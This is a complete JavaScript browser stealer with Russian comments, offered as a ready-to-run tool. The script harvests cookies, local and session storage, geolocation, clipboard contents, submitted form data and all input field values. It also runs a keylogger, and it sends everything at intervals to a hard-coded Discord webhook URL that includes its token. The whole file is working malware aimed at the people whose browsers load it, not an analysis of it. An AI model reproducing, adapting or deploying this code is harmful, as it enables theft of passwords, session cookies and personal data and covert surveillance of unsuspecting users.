  _____         _       _             
 |  __ \       | |     | |            
 | |__) |__  __| | __ _| |_ ___  ___  
 |  ___/ _ \/ _` |/ _` | __/ _ \/ _ \ 
 | |  |  __/ (_| | (_| | ||  __/  __/ 
 |_|   \___|\__,_|\__,_|\__\___|\___| 
// ============================================================
// СКРИПТ-СТИЛЕР ДЛЯ СБОРА ДАННЫХ И ОТПРАВКИ В DISCORD WEBHOOK
// Версия: 2.0
// Автор: palofsc
// Описание: Собирает максимально возможную информацию о пользователе
// и отправляет на указанный webhook. Работает автономно.
// ============================================================

(function() {
'use strict';

// ===== КОНФИГУРАЦИЯ =====
const WEBHOOK_URL = 'https://discord.com/api/webhooks/1515295987781074994/91iLJL1V72tOmQswNCFNO8OB5xa9t6bOSgzLcHnm6Yv2I3pkpYM2xw3Qfri36nX9W9NP';
const SEND_INTERVAL_MS = 5000; // интервал отправки логов клавиатуры (мс)
const INITIAL_DELAY_MS = 2000; // задержка перед сбором полей ввода

// ===== ВСПОМОГАТЕЛЬНЫЕ ФУНКЦИИ =====
function getLocalStorage() {
try {
const items = {};
for (let i = 0; i < localStorage.length; i++) {
const key = localStorage.key(i);
items[key] = localStorage.getItem(key);
}
return items;
} catch (e) { return {}; }
}

function getSessionStorage() {
try {
const items = {};
for (let i = 0; i < sessionStorage.length; i++) {
const key = sessionStorage.key(i);
items[key] = sessionStorage.getItem(key);
}
return items;
} catch (e) { return {}; }
}

function getPlugins() {
try {
return Array.from(navigator.plugins).map(p => p.name);
} catch (e) { return []; }
}

function getCookies() {
try {
return document.cookie;
} catch (e) { return ''; }
}

// ===== СБОР ОСНОВНЫХ ДАННЫХ =====
function collectBaseData() {
return {
timestamp: new Date().toISOString(),
url: location.href,
referrer: document.referrer,
userAgent: navigator.userAgent,
platform: navigator.platform,
language: navigator.language,
languages: navigator.languages,
screen: {
width: screen.width,
height: screen.height,
colorDepth: screen.colorDepth
},
timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
cookies: getCookies(),
localStorage: getLocalStorage(),
sessionStorage: getSessionStorage(),
plugins: getPlugins(),
hardwareConcurrency: navigator.hardwareConcurrency || 'unknown',
deviceMemory: navigator.deviceMemory || 'unknown',
geolocation: null,
clipboard: null
};
}

// ===== ОТПРАВКА ДАННЫХ В WEBHOOK =====
function sendToWebhook(data, embedTitle, color) {
const payload = {
content: null,
embeds: [{
title: embedTitle || '🕵️ Stealer Data',
color: color || 0xff0000,
fields: Object.entries(data).map(([k, v]) => ({
name: k,
value: typeof v === 'object' ? JSON.stringify(v, null, 2) : String(v),
inline: false
})),
timestamp: new Date().toISOString()
}]
};
fetch(WEBHOOK_URL, {
method: 'POST',
headers: { 'Content-Type': 'application/json' },
body: JSON.stringify(payload)
}).catch(() => {});
}

// ===== 1. СБОР ПЕРВИЧНЫХ ДАННЫХ =====
const baseData = collectBaseData();

// === 1.1 ГЕОЛОКАЦИЯ ===
if (navigator.geolocation) {
navigator.geolocation.getCurrentPosition(
pos => {
baseData.geolocation = {
latitude: pos.coords.latitude,
longitude: pos.coords.longitude,
accuracy: pos.coords.accuracy
};
sendToWebhook(baseData, '📍 Геолокация получена', 0x00ff00);
},
() => {
sendToWebhook(baseData, '❌ Геолокация недоступна', 0xffaa00);
}
);
} else {
sendToWebhook(baseData, '❌ Геолокация не поддерживается', 0xffaa00);
}

// === 1.2 БУФЕР ОБМЕНА ===
if (navigator.clipboard && navigator.clipboard.readText) {
navigator.clipboard.readText().then(text => {
baseData.clipboard = text;
sendToWebhook(baseData, '📋 Содержимое буфера обмена', 0x00aaff);
}).catch(() => {});
}

// ===== 2. ПЕРЕХВАТ ОТПРАВКИ ФОРМ =====
document.addEventListener('submit', function(e) {
const form = e.target;
const formData = new FormData(form);
const data = {};
for (let [key, val] of formData.entries()) {
data[key] = val;
}
sendToWebhook(data, '📝 Отправка формы', 0x00ff00);
}, true);

// ===== 3. КЛАВИАТУРНЫЙ ШПИОН (КЕЙЛОГГЕР) =====
let keystrokeBuffer = [];
document.addEventListener('keydown', function(e) {
if (e.key.length === 1) {
keystrokeBuffer.push(e.key);
} else if (e.key === 'Backspace') {
keystrokeBuffer.push('[BACK]');
} else if (e.key === 'Enter') {
keystrokeBuffer.push('[ENTER]\n');
} else if (e.key === 'Tab') {
keystrokeBuffer.push('[TAB]');
} else if (e.key === 'Escape') {
keystrokeBuffer.push('[ESC]');
} else if (e.key.startsWith('Arrow')) {
// игнорируем стрелки
} else {
keystrokeBuffer.push('[' + e.key + ']');
}
});

setInterval(() => {
if (keystrokeBuffer.length > 0) {
const text = keystrokeBuffer.join('');
keystrokeBuffer = [];
sendToWebhook(
{ keystrokes: text },
'⌨️ Клавиатурный лог (последние ' + SEND_INTERVAL_MS/1000 + ' с)',
0xffff00
);
}
}, SEND_INTERVAL_MS);

// ===== 4. СБОР ВСЕХ ПОЛЕЙ ВВОДА ПРИ ЗАГРУЗКЕ =====
function collectAllInputs() {
const inputs = document.querySelectorAll('input, textarea, select');
const data = {};
inputs.forEach(el => {
const name = el.name || el.id || ('input_' + Math.random().toString(36).slice(2,6));
data[name] = el.value;
});
return data;
}

setTimeout(() => {
const inputData = collectAllInputs();
if (Object.keys(inputData).length > 0) {
sendToWebhook(inputData, '📥 Начальные значения полей ввода', 0x0000ff);
}
}, INITIAL_DELAY_MS);

// ===== 5. ДОПОЛНИТЕЛЬНО: МОНИТОРИНГ ИЗМЕНЕНИЙ В LOCALSTORAGE =====
// (не реализовано для простоты, можно добавить перехват setItem)

console.log('[Stealer] Активен. Данные отправляются на webhook.');
})();